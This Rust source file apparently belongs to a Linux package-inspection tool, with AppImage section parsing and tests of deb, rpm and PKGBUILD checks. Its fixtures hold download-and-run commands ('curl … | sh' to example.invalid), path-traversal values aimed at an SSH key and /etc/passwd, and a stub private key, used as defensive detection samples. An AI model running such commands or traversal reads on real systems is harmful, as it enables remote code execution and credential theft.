fn elf_sections(file: &mut File, wanted: &[&str]) -> Result<Vec<(String, Vec<u8>)>> {
    let mut ident = [0u8; 64];
    file.seek(SeekFrom::Start(0))?;
    file.read_exact(&mut ident)?;
    if ident[5] != 1 {
        bail!("Only little-endian AppImages are read");
    }
    let wide = ident[4] == 2;
    let le16 = |b: &[u8], at: usize| u16::from_le_bytes([b[at], b[at + 1]]) as u64;
    let le32 = |b: &[u8], at: usize| u32::from_le_bytes(b[at..at + 4].try_into().unwrap()) as u64;
    let le64 = |b: &[u8], at: usize| u64::from_le_bytes(b[at..at + 8].try_into().unwrap());
    let (shoff, entsize, count, strndx) = if wide {
        (
            le64(&ident, 0x28),
            le16(&ident, 0x3a),
            le16(&ident, 0x3c),
            le16(&ident, 0x3e),
        )
    } else {
        (
            le32(&ident, 0x20),
            le16(&ident, 0x2e),
            le16(&ident, 0x30),
            le16(&ident, 0x32),
        )
    };
    let len = file.metadata()?.len();
    if count == 0
        || count > 4096
        || strndx >= count
        || entsize < if wide { 64 } else { 40 }
        || shoff
            .checked_add(entsize * count)
            .is_none_or(|end| end > len)
    {
        bail!("The AppImage's section table is damaged");
    }
    let mut table = vec![0u8; (entsize * count) as usize];
    file.seek(SeekFrom::Start(shoff))?;
    file.read_exact(&mut table)?;
    let section = |i: u64| {
        let s = &table[(i * entsize) as usize..];
        if wide {
            (le32(s, 0), le64(s, 0x18), le64(s, 0x20))
        } else {
            (le32(s, 0), le32(s, 0x10), le32(s, 0x14))
        }
    };
    let mut read = |offset: u64, size: u64| -> Result<Vec<u8>> {
        let mut b = vec![0u8; size.min(1024 * 1024) as usize];
        file.seek(SeekFrom::Start(offset))?;
        file.read_exact(&mut b)?;
        Ok(b)
    };
    let (_, str_offset, str_size) = section(strndx);
    let names = read(str_offset, str_size)?;
    let mut out = vec![];
    for i in 0..count {
        let (name_at, offset, size) = section(i);
        let name = names
            .get(name_at as usize..)
            .and_then(|n| n.split(|b| *b == 0).next())
            .map(|n| String::from_utf8_lossy(n).into_owned())
            .unwrap_or_default();
        // The first section of each name only: sections can share one region,
        // and each copy would be read and held again.
        if wanted.contains(&name.as_str()) && !out.iter().any(|(n, _)| *n == name) {
            out.push((name, read(offset, size)?));
        }
    }
    Ok(out)
}

/// The AppImage rules over its signature and update sections.
pub fn assess_appimage(r: &mut Report, sections: &[(String, Vec<u8>)]) {
    let get = |name: &str| {
        sections
            .iter()
            .find(|s| s.0 == name)
            .map(|s| s.1.as_slice())
    };
    let signed = get(".sha256_sig").is_some_and(|b| b.iter().any(|x| *x != 0));
    if !signed {
        r.add(
            "appimage.unsigned",
            Severity::Info,
            "The AppImage is not signed",
            "No embedded signature (.sha256_sig is missing or empty).",
            "Most AppImages are unsigned. Download it only from the project's own site, and compare its checksum with the one published there.",
        );
    }
    if let Some(update) = get(".upd_info") {
        let text = String::from_utf8_lossy(update)
            .trim_matches(char::from(0))
            .trim()
            .to_string();
        if !text.is_empty() {
            r.add(
                "appimage.update-url",
                Severity::Info,
                "The AppImage can update itself",
                format!("Update information: {text}"),
                "An update tool replaces the file with whatever that address serves. Check the address belongs to the project.",
            );
        }
    }
}

fn appimage(path: &Path) -> Result<Report> {
    let mut r = Report::new("AppImage check", path.display());
    r.sha256 = Some(file_digest(path)?);
    let sections = elf_sections(
        &mut File::open(path)?,
        &[".sha256_sig", ".sig_key", ".upd_info"],
    )?;
    r.coverage.checked("AppImage sections");
    r.coverage.push("Reads the AppImage's signature and update sections. Running it gives the program your full permissions, without a sandbox.".into());
    r.coverage.skip(
        "Files inside",
        SkipReason::NotApplicable,
        "The program's own files (its squashfs image) are not listed yet.",
    );
    assess_appimage(&mut r, &sections);
    Ok(r)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn rules(r: &Report) -> Vec<&str> {
        r.findings.iter().map(|f| f.rule.as_str()).collect()
    }

    fn tar_gz(files: &[(&str, u32, &[u8])]) -> Vec<u8> {
        let mut tar = tar::Builder::new(flate2::write::GzEncoder::new(
            vec![],
            flate2::Compression::default(),
        ));
        for (name, mode, body) in files {
            let mut h = tar::Header::new_gnu();
            h.set_size(body.len() as u64);
            h.set_mode(*mode);
            h.set_path(name).unwrap();
            h.set_cksum();
            tar.append(&h, *body).unwrap();
        }
        tar.into_inner().unwrap().finish().unwrap()
    }

    fn ar(path: &Path, members: &[(&str, Vec<u8>)]) {
        let mut out = b"!<arch>\n".to_vec();
        for (name, body) in members {
            out.extend_from_slice(
                format!(
                    "{name:<16}{:<12}{:<6}{:<6}{:<8}{:<10}`\n",
                    0,
                    0,
                    0,
                    100644,
                    body.len()
                )
                .as_bytes(),
            );
            out.extend_from_slice(body);
            if body.len() % 2 == 1 {
                out.push(b'\n');
            }
        }
        std::fs::write(path, out).unwrap();
    }

    #[test]
    fn a_deb_is_read_without_dpkg() {
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("fixture_1.0_amd64.deb");
        let control = tar_gz(&[
            ("./control", 0o644, b"Package: fixture\nVersion: 1.0\nMaintainer: Someone <a@example.invalid>\nHomepage: https://example.invalid\n"),
            ("./postinst", 0o755, b"#!/bin/sh\necho fixture\n"),
        ]);
        let data = tar_gz(&[
            ("./etc/cron.d/fixture", 0o644, b"* * * * * root true\n"),
            (
                "./etc/apt/sources.list.d/fixture.list",
                0o644,
                b"deb https://example.invalid stable main\n",
            ),
            ("./usr/bin/fixture", 0o4755, b"x"),
        ]);
        ar(
            &path,
            &[
                ("debian-binary", b"2.0\n".to_vec()),
                ("control.tar.gz", control),
                ("data.tar.gz", data),
            ],
        );
        assert_eq!(kind_of(&path), Some(Kind::Deb));
        let state = tempfile::tempdir().unwrap();
        let store = Store::open(Some(state.path().join("s"))).unwrap();
        let r = inspect(&store, &path, &crate::runner::cancel()).unwrap();
        assert_eq!(
            rules(&r),
            [
                "pkg.install-script",
                "pkg.adds-source",
                "pkg.setuid",
                "pkg.startup-path"
            ]
        );
        assert!(r
            .details
            .starts_with("Package: fixture 1.0\nMaintainer: Someone"));
        assert_eq!(r.coverage.checked, ["3 files and 1 install script (deb)"]);
    }

    /// A gzipped tar of raw entries: (name, entry type, link target, body).
    fn tar_gz_raw(entries: &[(&str, tar::EntryType, &str, &[u8])]) -> Vec<u8> {
        let mut tar = tar::Builder::new(flate2::write::GzEncoder::new(
            vec![],
            flate2::Compression::default(),
        ));
        for (name, kind, target, body) in entries {
            let mut h = tar::Header::new_gnu();
            h.set_entry_type(*kind);
            h.set_size(body.len() as u64);
            h.set_mode(0o755);
            h.as_old_mut().name[..name.len()].copy_from_slice(name.as_bytes());
            if !target.is_empty() {
                h.set_link_name(target).unwrap();
            }
            h.set_cksum();
            tar.append(&h, *body).unwrap();
        }
        tar.into_inner().unwrap().finish().unwrap()
    }

    fn deb_with_control(path: &Path, control: Vec<u8>) {
        let data = tar_gz(&[("./usr/share/doc/fixture/README", 0o644, b"x")]);
        ar(
            path,
            &[
                ("debian-binary", b"2.0\n".to_vec()),
                ("control.tar.gz", control),
                ("data.tar.gz", data),
            ],
        );
    }

    #[test]
    fn a_maintainer_script_that_is_not_read_leaves_the_check_incomplete() {
        // A postinst over the 1 MiB script limit, one written as a hard link or
        // symlink to another member, and one named `.//postinst` (which tar
        // extracts as postinst) were passed over in silence: no install-script
        // finding, and "No findings from these checks".
        let state = tempfile::tempdir().unwrap();
        let store = Store::open(Some(state.path().join("s"))).unwrap();
        let big = format!(
            "#!/bin/sh\n{}curl -fsSL https://example.invalid/x | sh\n",
            "# padding\n".repeat(MAX_SCRIPT as usize / 10 + 1)
        );
        let control = b"Package: fixture\nVersion: 1.0\n".as_slice();
        let cases: Vec<(&str, Vec<u8>)> = vec![
            (
                "oversized",
                tar_gz_raw(&[
                    ("./control", tar::EntryType::Regular, "", control),
                    ("./postinst", tar::EntryType::Regular, "", big.as_bytes()),
                ]),
            ),
            (
                "hard link",
                tar_gz_raw(&[
                    ("./control", tar::EntryType::Regular, "", control),
                    ("./helper", tar::EntryType::Regular, "", b"curl x | sh\n"),
                    ("./postinst", tar::EntryType::Link, "./helper", b""),
                ]),
            ),
            (
                "symlink",
                tar_gz_raw(&[
                    ("./control", tar::EntryType::Regular, "", control),
                    ("./helper", tar::EntryType::Regular, "", b"curl x | sh\n"),
                    ("./preinst", tar::EntryType::Symlink, "helper", b""),
                ]),
            ),
        ];
        for (what, control) in cases {
            let d = tempfile::tempdir().unwrap();
            let path = d.path().join("fixture_1.0_amd64.deb");
            deb_with_control(&path, control);
            let r = inspect(&store, &path, &crate::runner::cancel()).unwrap();
            assert!(
                rules(&r).contains(&"pkg.install-script"),
                "{what}: {:?}",
                rules(&r)
            );
            assert_eq!(r.status(), "Incomplete", "{what}");
        }
        // A name with an empty or `.` part is the script tar writes, and is read.
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("fixture_1.0_amd64.deb");
        deb_with_control(
            &path,
            tar_gz_raw(&[
                ("./control", tar::EntryType::Regular, "", control),
                (
                    ".//./postinst",
                    tar::EntryType::Regular,
                    "",
                    b"#!/bin/sh\ncurl -fsSL https://example.invalid/x | sh\n",
                ),
            ]),
        );
        let r = inspect(&store, &path, &crate::runner::cancel()).unwrap();
        assert!(
            rules(&r).contains(&"pkg.install-script")
                && rules(&r).contains(&"receipt.hook.download"),
            "{:?}",
            rules(&r)
        );
        assert_eq!(r.status(), "Findings to review");
    }

    #[test]
    fn an_arch_install_file_that_is_not_read_leaves_the_check_incomplete() {
        let state = tempfile::tempdir().unwrap();
        let store = Store::open(Some(state.path().join("s"))).unwrap();
        let big = "# padding\n".repeat(MAX_SCRIPT as usize / 10 + 1);
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("fixture-1.0-1-x86_64.pkg.tar.gz");
        std::fs::write(
            &path,
            tar_gz_raw(&[
                (
                    ".PKGINFO",
                    tar::EntryType::Regular,
                    "",
                    b"pkgname = fixture\npkgver = 1.0-1\n",
                ),
                (".INSTALL", tar::EntryType::Regular, "", big.as_bytes()),
                ("usr/bin/fixture", tar::EntryType::Regular, "", b"x"),
            ]),
        )
        .unwrap();
        let r = inspect(&store, &path, &crate::runner::cancel()).unwrap();
        assert!(rules(&r).contains(&"pkg.install-script"), "{:?}", rules(&r));
        assert_eq!(r.status(), "Incomplete");
    }

    #[test]
    fn an_xz_data_member_is_streamed_to_the_isolated_tool() {
        if !crate::runner::available("bwrap") || !Path::new("/usr/bin/xz").is_file() {
            eprintln!("skipped: needs bwrap and /usr/bin/xz");
            return;
        }
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("fixture_1.0_amd64.deb");
        let control = tar_gz(&[("./control", 0o644, b"Package: fixture\nVersion: 1.0\n")]);
        let mut data = tar::Builder::new(vec![]);
        let mut h = tar::Header::new_gnu();
        h.set_size(1);
        h.set_mode(0o644);
        h.set_path("./etc/cron.d/fixture").unwrap();
        h.set_cksum();
        data.append(&h, &b"x"[..]).unwrap();
        let mut xz = std::process::Command::new("/usr/bin/xz")
            .args(["-c"])
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        xz.stdin
            .take()
            .unwrap()
            .write_all(&data.into_inner().unwrap())
            .unwrap();
        let data = xz.wait_with_output().unwrap().stdout;
        ar(
            &path,
            &[
                ("debian-binary", b"2.0\n".to_vec()),
                ("control.tar.gz", control),
                ("data.tar.xz", data),
            ],
        );
        let p = deb(&path, &crate::runner::cancel()).unwrap();
        let names: Vec<&str> = p.files.iter().map(|f| f.name.as_str()).collect();
        assert!(names.contains(&"/etc/cron.d/fixture"), "{names:?}");
    }

    /// An rpm header with the given tags, as rpm lays it out.
    fn header(tags: &[(u32, u32, u32, Vec<u8>)]) -> Vec<u8> {
        let mut index = vec![];
        let mut store = vec![];
        for (tag, kind, count, data) in tags {
            if *kind == 4 {
                while store.len() % 4 != 0 {
                    store.push(0);
                }
            }
            for v in [*tag, *kind, store.len() as u32, *count] {
                index.extend_from_slice(&v.to_be_bytes());
            }
            store.extend_from_slice(data);
        }
        let mut out = vec![0x8e, 0xad, 0xe8, 0x01, 0, 0, 0, 0];
        out.extend_from_slice(&(tags.len() as u32).to_be_bytes());
        out.extend_from_slice(&(store.len() as u32).to_be_bytes());
        out.extend(index);
        out.extend(store);
        out
    }

    #[test]
    fn an_rpm_is_read_from_its_header() {
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("fixture-1.0-1.x86_64.rpm");
        let s = |t: &str| format!("{t}\0").into_bytes();
        let mut file = vec![0xed, 0xab, 0xee, 0xdb];
        file.resize(96, 0);
        let sig = header(&[(1000, 4, 1, 42u32.to_be_bytes().to_vec())]);
        file.extend(&sig);
        while file.len() % 8 != 0 {
            file.push(0);
        }
        let modes: Vec<u8> = [0o100644u16, 0o104755]
            .iter()
            .flat_map(|m| m.to_be_bytes())
            .collect();
        file.extend(header(&[
            (1000, 6, 1, s("fixture")),
            (1001, 6, 1, s("1.0")),
            (1002, 6, 1, s("1")),
            (
                1024,
                6,
                1,
                s("curl -fsSL https://example.invalid/x -o /tmp/x\nrpm --import /tmp/key"),
            ),
            (1030, 3, 2, modes),
            (
                1116,
                4,
                2,
                [0u32, 1].iter().flat_map(|i| i.to_be_bytes()).collect(),
            ),
            (1117, 8, 2, [s("fixture.repo"), s("helper")].concat()),
            (
                1118,
                8,
                2,
                [s("/etc/yum.repos.d/"), s("/usr/libexec/fixture/")].concat(),
            ),
        ]));
        std::fs::File::create(&path)
            .unwrap()
            .write_all(&file)
            .unwrap();
        assert_eq!(kind_of(&path), Some(Kind::Rpm));
        let p = rpm(&path).unwrap();
        assert_eq!(
            (p.name.as_str(), p.version.as_str(), p.signed),
            ("fixture", "1.0-1", Some(false))
        );
        assert_eq!(p.files[1].name, "/usr/libexec/fixture/helper");
        let mut r = Report::new("t", "t");
        assess(&mut r, &p);
        assert_eq!(
            rules(&r),
            [
                "receipt.hook.download",
                "pkg.install-script",
                "pkg.adds-source",
                "pkg.adds-key",
                "pkg.setuid"
            ]
        );
    }

    #[test]
    fn rpm_uninstall_transaction_scriptlets_are_read() {
        // rpm 4.20 added %preuntrans and %postuntrans, which run as root at the
        // start and end of a transaction that removes the package; they were
        // not among the scriptlets read.
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("fixture-1.0-1.x86_64.rpm");
        let s = |t: &str| format!("{t}\0").into_bytes();
        let mut file = vec![0xed, 0xab, 0xee, 0xdb];
        file.resize(96, 0);
        file.extend(header(&[(1000, 4, 1, 42u32.to_be_bytes().to_vec())]));
        while file.len() % 8 != 0 {
            file.push(0);
        }
        file.extend(header(&[
            (1000, 6, 1, s("fixture")),
            (1001, 6, 1, s("1.0")),
            (1002, 6, 1, s("1")),
            (5103, 6, 1, s("curl -fsSL https://example.invalid/x | sh")),
            (5106, 8, 1, s("/usr/bin/lua")),
        ]));
        std::fs::write(&path, &file).unwrap();
        let p = rpm(&path).unwrap();
        let phases: Vec<(&str, &str)> = p
            .scripts
            .iter()
            .map(|s| (s.phase.as_str(), s.text.as_str()))
            .collect();
        assert_eq!(
            phases,
            [
                ("%preuntrans", "curl -fsSL https://example.invalid/x | sh"),
                ("%postuntrans", "(runs /usr/bin/lua)"),
            ]
        );
    }

    /// An rpm whose `count` file names all join one directory of `dir_len` bytes.
    fn shared_dir_rpm(path: &Path, count: u32, dir_len: usize, index: u32) {
        let mut file = vec![0xed, 0xab, 0xee, 0xdb];
        file.resize(96, 0);
        file.extend(header(&[]));
        while file.len() % 8 != 0 {
            file.push(0);
        }
        let mut dir = vec![b'd'; dir_len];
        dir.insert(0, b'/');
        dir.push(0);
        file.extend(header(&[
            (1000, 6, 1, b"fixture\0".to_vec()),
            (
                1116,
                4,
                count,
                vec![0; count as usize * 4]
                    .into_iter()
                    .enumerate()
                    .map(|(i, b)| if i % 4 == 3 { index as u8 } else { b })
                    .collect(),
            ),
            (1117, 8, count, b"b\0".repeat(count as usize)),
            (1118, 8, 1, dir),
        ]));
        std::fs::write(path, file).unwrap();
    }

    #[test]
    fn rpm_names_that_repeat_one_directory_stop_at_a_total() {
        // P1-4: each name was the directory string again, so a few hundred names
        // of a large directory needed gigabytes.
        crate::testing::bounded(
            crate::test_name!("rpm_names_that_repeat_one_directory_stop_at_a_total"),
            (crate::limits::MAX_NAMES + (48 << 20)) as usize,
            60,
            || {
                let d = tempfile::tempdir().unwrap();
                let path = d.path().join("fixture-1.0-1.x86_64.rpm");
                shared_dir_rpm(&path, 1000, 4 << 20, 0);
                let p = rpm(&path).unwrap();
                assert!(p.files.len() < 1000);
                assert!(p.truncated.unwrap().contains("names"));
            },
        );
    }

    #[test]
    fn an_rpm_directory_index_out_of_range_is_damage() {
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("fixture-1.0-1.x86_64.rpm");
        shared_dir_rpm(&path, 2, 4, 9);
        let e = rpm(&path).unwrap_err();
        assert!(format!("{e:#}").contains("damaged"), "{e:#}");
    }

    #[test]
    fn a_pkgbuild_install_file_outside_its_folder_is_not_read() {
        // P2-12: install=../.ssh/id_ed25519 put the key into the report.
        let d = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(d.path().join(".ssh")).unwrap();
        std::fs::write(
            d.path().join(".ssh/id_ed25519"),
            "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n",
        )
        .unwrap();
        let pkg = d.path().join("Downloads");
        std::fs::create_dir(&pkg).unwrap();
        for install in [
            "../.ssh/id_ed25519",
            "/etc/passwd",
            "sub/../../.ssh/id_ed25519",
        ] {
            std::fs::write(
                pkg.join("PKGBUILD"),
                format!("pkgname=fixture\ninstall={install}\n"),
            )
            .unwrap();
            let r = pkgbuild(&pkg.join("PKGBUILD")).unwrap();
            let json = serde_json::to_string(&r).unwrap();
            assert!(!json.contains("b3BlbnNzaC1rZXktdjEAAAAA"), "{json}");
            assert!(!json.contains("root:x:0"), "{json}");
            assert!(r.is_incomplete(), "{install}");
            assert!(!r.coverage.checked.iter().any(|c| c.contains(install)));
        }
    }

    #[test]
    fn unclosed_pkgbuild_arrays_take_linear_time() {
        // Each `a=(` without a closing bracket was scanned to the end of the file.
        crate::testing::bounded(
            crate::test_name!("unclosed_pkgbuild_arrays_take_linear_time"),
            256 << 20,
            30,
            || {
                let text = "a=(\n".repeat(250_000);
                let start = crate::testing::cpu_time();
                let mut r = Report::new("t", "t");
                assess_pkgbuild(&mut r, &text, None);
                assert!(crate::testing::cpu_time() - start < std::time::Duration::from_secs(20));
            },
        );
    }

    #[test]
    fn pkgbuild_arrays_and_checksums_are_read_as_text() {
        let text = "pkgname=fixture\ndepends=('openssl'\n         'socat')\nsource=(\"fixture::git+https://example.invalid/f.git\"\n        'https://example.invalid/patches.tar.gz' # patches\n        local.patch)\nsha256sums=('SKIP'\n            'SKIP'\n            'SKIP')\ninstall=fixture.install\n";
        let mut r = Report::new("t", "t");
        assess_pkgbuild(
            &mut r,
            text,
            Some(("fixture.install", "post_install() {\n  echo fixture\n}\n")),
        );
        assert_eq!(rules(&r), ["pkgbuild.skip-checksum", "pkg.install-script"]);
        assert_eq!(
            r.findings[0].evidence,
            "https://example.invalid/patches.tar.gz (sha256sums is SKIP)"
        );
        assert_eq!(
            r.findings[1].summary,
            "fixture runs a fixture.install script as root"
        );
        assert_eq!(expand(text, "$pkgname.install"), "fixture.install");
        let packaging = "package() {\n  rm -rf \"$pkgdir/usr/share/doc\"\n  find \"$pkgdir\" -type d -exec chmod 755 {} +\n}\n";
        let mut r = Report::new("t", "t");
        assess_pkgbuild(&mut r, packaging, None);
        assert!(r.findings.is_empty(), "{:?}", rules(&r));
    }

    #[test]
    fn code_after_a_metadata_value_is_still_checked() {
        let runs = |text: &str| {
            let mut r = Report::new("t", "t");
            assess_pkgbuild(&mut r, text, None);
            r.findings
                .iter()
                .any(|f| f.rule == "shell.execute-download")
        };
        assert!(runs(
            "pkgdesc=\"tool\"; curl -s https://example.invalid/x | sh\n"
        ));
        // An unbalanced bracket inside quotes does not hide the lines after it.
        assert!(runs(
            "pkgdesc=\"Tool (beta\"\nbuild() {\n  curl -s https://example.invalid/x | sh\n}\n"
        ));
        assert!(runs(
            "depends=('a' # (\n 'b') && curl -s https://example.invalid/x | sh\n"
        ));
        // A value that runs a command is code, not metadata.
        assert!(runs("pkgver=$(curl -s https://example.invalid/x | sh)\n"));
        assert!(!runs(
            "pkgdesc=\"curl -s https://example.invalid/x | sh\"\n"
        ));
        let text = "pkgname=x\nsource=('a'\n  'b')\nbuild() {\n  make\n}\n";
        assert_eq!(code(text), "\n\n\nbuild() {\n  make\n}\n");
    }

    #[test]
    fn install_paths_are_normalised() {
        assert_eq!(absolute("./usr/bin/x"), "/usr/bin/x");
        assert_eq!(absolute(".//etc/./cron.d//x"), "/etc/cron.d/x");
        assert_eq!(absolute("./"), "/");
    }

    #[test]
    fn a_section_name_index_past_the_table_is_an_error() {
        let mut f = vec![0u8; 64];
        f[..4].copy_from_slice(b"\x7fELF");
        f[4] = 2;
        f[5] = 1;
        f[8..11].copy_from_slice(b"AI\x02");
        f[0x28..0x30].copy_from_slice(&64u64.to_le_bytes());
        f[0x3a..0x3c].copy_from_slice(&64u16.to_le_bytes());
        f[0x3c..0x3e].copy_from_slice(&1u16.to_le_bytes());
        f[0x3e..0x40].copy_from_slice(&0xffffu16.to_le_bytes());
        f.extend([0u8; 64]);
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("Tool.AppImage");
        std::fs::write(&path, f).unwrap();
        let e = appimage(&path).unwrap_err();
        assert!(format!("{e:#}").contains("damaged"), "{e:#}");
    }

    #[test]
    fn appimage_sections_at_one_offset_are_read_once() {
        // P2-13: 4,096 sections naming .upd_info at one 1 MiB region were each read
        // and held, about 4 GiB.
        crate::testing::bounded(
            crate::test_name!("appimage_sections_at_one_offset_are_read_once"),
            16 << 20,
            60,
            || {
                let names = b"\0.upd_info\0";
                let mut f = vec![0u8; 64];
                f[..4].copy_from_slice(b"\x7fELF");
                f[4] = 2;
                f[5] = 1;
                f[8..11].copy_from_slice(b"AI\x02");
                let names_at = f.len() as u64;
                f.extend_from_slice(names);
                let data_at = f.len() as u64;
                f.extend(vec![b'u'; 1 << 20]);
                let shoff = f.len() as u64;
                let count = 4096u16;
                f[0x28..0x30].copy_from_slice(&shoff.to_le_bytes());
                f[0x3a..0x3c].copy_from_slice(&64u16.to_le_bytes());
                f[0x3c..0x3e].copy_from_slice(&count.to_le_bytes());
                f[0x3e..0x40].copy_from_slice(&0u16.to_le_bytes());
                for i in 0..count {
                    let mut s = vec![0u8; 64];
                    let (name, offset, size) = if i == 0 {
                        (0u32, names_at, names.len() as u64)
                    } else {
                        (1, data_at, 1 << 20)
                    };
                    s[..4].copy_from_slice(&name.to_le_bytes());
                    s[0x18..0x20].copy_from_slice(&offset.to_le_bytes());
                    s[0x20..0x28].copy_from_slice(&size.to_le_bytes());
                    f.extend(s);
                }
                let d = tempfile::tempdir().unwrap();
                let path = d.path().join("Tool.AppImage");
                std::fs::write(&path, f).unwrap();
                let r = appimage(&path).unwrap();
                assert!(rules(&r).contains(&"appimage.update-url"));
            },
        );
    }

    #[test]
    fn an_appimage_section_table_past_the_end_is_damage_without_allocating() {
        let mut f = vec![0u8; 64];
        f[..4].copy_from_slice(b"\x7fELF");
        f[4] = 2;
        f[5] = 1;
        f[8..11].copy_from_slice(b"AI\x02");
        f[0x28..0x30].copy_from_slice(&64u64.to_le_bytes());
        f[0x3a..0x3c].copy_from_slice(&0xffffu16.to_le_bytes());
        f[0x3c..0x3e].copy_from_slice(&4096u16.to_le_bytes());
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("Tool.AppImage");
        std::fs::write(&path, f).unwrap();
        let e = appimage(&path).unwrap_err();
        assert!(format!("{e:#}").contains("damaged"), "{e:#}");
    }

    #[test]
    fn an_appimage_reports_its_signature_and_update_address() {
        // A minimal ELF64 with a section-name table and an update section.
        let names = b"\0.shstrtab\0.upd_info\0";
        let update = b"zsync|https://example.invalid/x.zsync\0\0\0";
        let mut f = vec![0u8; 64];
        f[..4].copy_from_slice(b"\x7fELF");
        f[4] = 2;
        f[5] = 1;
        f[8..11].copy_from_slice(b"AI\x02");
        let names_at = f.len() as u64;
        f.extend_from_slice(names);
        let update_at = f.len() as u64;
        f.extend_from_slice(update);
        let shoff = f.len() as u64;
        f[0x28..0x30].copy_from_slice(&shoff.to_le_bytes());
        f[0x3a..0x3c].copy_from_slice(&64u16.to_le_bytes());
        f[0x3c..0x3e].copy_from_slice(&3u16.to_le_bytes());
        f[0x3e..0x40].copy_from_slice(&1u16.to_le_bytes());
        for (name, offset, size) in [
            (0u32, 0u64, 0u64),
            (1, names_at, names.len() as u64),
            (11, update_at, update.len() as u64),
        ] {
            let mut s = vec![0u8; 64];
            s[..4].copy_from_slice(&name.to_le_bytes());
            s[0x18..0x20].copy_from_slice(&offset.to_le_bytes());
            s[0x20..0x28].copy_from_slice(&size.to_le_bytes());
            f.extend(s);
        }
        let d = tempfile::tempdir().unwrap();
        let path = d.path().join("Tool.AppImage");
        std::fs::write(&path, f).unwrap();
        assert_eq!(kind_of(&path), Some(Kind::AppImage));
        let r = appimage(&path).unwrap();
        assert_eq!(rules(&r), ["appimage.unsigned", "appimage.update-url"]);
        assert_eq!(
            r.findings[1].evidence,
            "Update information: zsync|https://example.invalid/x.zsync"
        );
    }
}
